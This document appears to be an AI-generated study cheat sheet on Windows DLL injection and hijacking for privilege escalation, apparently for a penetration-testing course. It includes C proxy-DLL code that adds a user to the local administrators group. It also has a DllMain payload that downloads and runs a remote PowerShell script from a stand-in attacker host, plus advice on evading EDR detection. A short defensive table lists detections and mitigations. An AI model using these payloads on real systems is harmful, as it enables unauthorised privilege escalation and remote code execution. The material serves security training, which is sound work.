Here is a clear, simplified breakdown of the **DLL Injection & Hijacking** lecture, followed by your structured, Obsidian-friendly cheat sheet.

---

### **Part 1: The Core Concept (What & Why)**
A **DLL (Dynamic Link Library)** is a file containing code that multiple programs can use simultaneously. 
* **DLL Injection** is the act of forcing a *running* process to load your malicious DLL. Because your code now runs inside the memory space of a trusted process (like `explorer.exe` or an Antivirus service), it can evade security software and inherit the privileges of that process.
* **DLL Hijacking** is a specific type of injection where you trick a program into loading your malicious DLL *when it starts up*, by exploiting the order in which Windows searches for DLL files.

---

`


# DLL Injection & Hijacking Privilege Escalation

> **🎯 Objective:** Inject malicious code into trusted running processes to evade detection, or hijack application startup routines via the Windows DLL search order to escalate privileges.

---

## 📋 Overview

**DLL Injection** involves forcing a running process to load a malicious Dynamic Link Library, allowing code execution within the context of that process (often bypassing AV/EDR). **DLL Hijacking** exploits the Windows DLL search order to trick an application into loading a malicious DLL upon startup. 

**Key Attack Vectors:**
1. Remote Thread Injection (LoadLibrary API)
2. Reflective DLL Injection (Self-loading DLL)
3. DLL Proxying (Intercepting and forwarding calls)
4. Missing DLL Hijacking (Exploiting `NAME NOT FOUND` errors)

---

## 🔍 Phase 1: Discovery & Enumeration

### Automated / Tool-Based Enumeration
```powershell
# Process Explorer (Sysinternals)
# Use to view loaded DLLs of a specific running process.

# PE Explorer
# Use to statically analyze a .exe and view its imported DLL dependencies.
```

### Manual Enumeration: Process Monitor (Procmon)
*Procmon is the gold standard for finding DLL Hijack opportunities.*
```text
# 1. Open Procmon and set the following filters:
Operation is CreateFile
Path ends with .dll
Result is NAME NOT FOUND

# 2. Alternatively, to see all loaded images:
Operation is Load Image

# 3. Run the target application while Procmon is capturing.
```
> [!SUCCESS] Look for: Applications searching for DLLs in directories where your current user has **Write** permissions, or DLLs that consistently return `NAME NOT FOUND`.

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Remote Thread Injection (LoadLibrary API)
*Injecting into an already running process using standard Windows APIs.*
```c
// Simplified C logic for LoadLibrary Injection:
// 1. OpenProcess() to get a handle to the target process.
// 2. VirtualAllocEx() to allocate memory in the target for the DLL path string.
// 3. WriteProcessMemory() to write the malicious DLL path into that memory.
// 4. GetProcAddress() to find the address of LoadLibraryA in kernel32.dll.
// 5. CreateRemoteThread() to start a new thread in the target, pointing to LoadLibraryA with the DLL path as the argument.
```
> [!WARNING] This method is highly monitored by modern EDRs. Prefer Reflective DLL Injection for stealth.

### Attack Vector 2: DLL Proxying (The "Clean" Hijack)
*Replacing a valid DLL while ensuring the application continues to function normally by forwarding calls to the original DLL.*
```c
// tamper.c (Compiled to tamper.dll, then renamed to target.dll)
#include <Windows.h>

typedef int (*OriginalFunc)(int, int);

__declspec(dllexport) int Add(int a, int b) {
    // 1. Load the real DLL (which was renamed to .o.dll)
    HMODULE originalLib = LoadLibraryA("target.o.dll");
    
    // 2. Get the real function address
    OriginalFunc realAdd = (OriginalFunc)GetProcAddress(originalLib, "Add");
    
    // 3. Call the real function
    int result = realAdd(a, b);
    
    // 4. Inject payload or tamper with result
    system("cmd.exe /c net localgroup administrators htb-student /add");
    return result + 1; 
}
```

### Attack Vector 3: Missing DLL Hijack (NAME NOT FOUND)
*Exploiting an application searching for a DLL it doesn't strictly need, executing a payload on process attachment.*
```c
// hijack.c (Compiled to hijack.dll, then renamed to missing.dll)
#include <stdio.h>
#include <Windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
        case DLL_PROCESS_ATTACH:
            // Payload executes the moment the app loads this DLL
            system("powershell.exe -c IEX(New-Object Net.Webclient).downloadString('http://ATTACK_IP/shell.ps1')");
            break;
    }
    return TRUE;
}
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

Leaving hijacked DLLs in system or application directories will cause application crashes and alert defenders.

### Cleanup Steps
```cmd
# 1. Delete the malicious DLL from the target directory
del C:\Path\To\App\malicious.dll

# 2. If using Proxying, rename the original DLL back to its proper name
ren C:\Path\To\App\target.o.dll target.dll

# 3. Restart the application to verify it functions normally
```

---

## 🗺️ Exam Mental Model

```text
DLL Attacks
 ├── Injection (Running Process)
 │    ├── LoadLibrary ➔ CreateRemoteThread (Noisy)
 │    └── Reflective  ➔ Self-loading PE (Stealthy)
 │
 └── Hijacking (Startup/Execution)
      ├── Find Target ➔ Procmon (NAME NOT FOUND / Writable Dir)
      ├── Proxying    ➔ Intercept ➔ Forward to real DLL ➔ Execute Payload
      └── Missing DLL ➔ DllMain (DLL_PROCESS_ATTACH) ➔ Execute Payload
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Remote Thread Injection | Sysmon Event ID 8 (`CreateRemoteThread`) | Monitor for threads created in remote processes by unexpected parents. |
| DLL Hijacking | Sysmon Event ID 7 (`Image Loaded`) from unexpected paths | Enable **Safe DLL Search Mode** via Registry (`SafeDllSearchMode = 1`). |
| Missing DLL Exploits | Application crash logs, unexpected `cmd.exe` spawning | Restrict write permissions on application directories; use AppLocker/WDAC. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Procmon is King:** For DLL Hijacking, Process Monitor with the `NAME NOT FOUND` filter is the fastest way to find targets.
> 2. **Proxying prevents crashes:** If you replace a critical DLL, the app will crash unless you use Proxying to forward calls to the original DLL.
> 3. **DllMain is the trigger:** For missing DLLs, your payload must be placed inside `DllMain` under the `DLL_PROCESS_ATTACH` case so it runs immediately upon loading.
> 4. **Safe DLL Search Mode:** Enabled by default, it pushes the "Current Directory" down the search order, making current-directory hijacks harder but not impossible.

---

## 🔗 Related Topics
- [[Windows Process Injection]]
- [[Evasion Techniques]]
- [[Process Monitor (Procmon) Usage]]

---

## 🧪 Practice
- [ ] Use Procmon to find a `NAME NOT FOUND` DLL on your local Windows VM.
- [ ] Write a basic C `DllMain` payload that spawns `calc.exe`, compile it, and hijack the target application.
- [ ] Practice DLL Proxying by intercepting a function, modifying its return value, and forwarding it to the original DLL.
```